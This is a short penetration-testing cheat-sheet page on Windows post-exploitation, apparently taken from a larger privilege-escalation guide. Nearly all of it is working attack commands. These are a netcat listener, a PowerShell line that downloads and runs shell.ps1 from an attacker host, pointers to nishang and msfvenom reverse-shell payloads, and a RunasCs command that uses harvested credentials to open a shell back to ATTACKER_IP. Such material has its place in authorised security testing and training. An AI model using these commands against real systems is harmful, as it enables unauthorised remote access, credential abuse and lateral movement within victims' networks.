---
title: Stabilize and move
description: Catch a PowerShell reverse shell and run commands as another user with RunasCs.
status: unverified
origin: privilege-escalation/windows-privesc.md §11
related:
  - post-exploitation/shells
  - post-exploitation/lateral-movement
---

```text
# Reverse shell listener on attacker:  nc -lvnp 443
PS> IEX(IWR http://ATTACKER_IP/shell.ps1 -UseBasicParsing)
# nishang Invoke-PowerShellTcp, or msfvenom windows/x64/shell_reverse_tcp
# RunasCs for creds-in-hand lateral:
C:\> RunasCs.exe USER PASS cmd.exe -r ATTACKER_IP:443
```
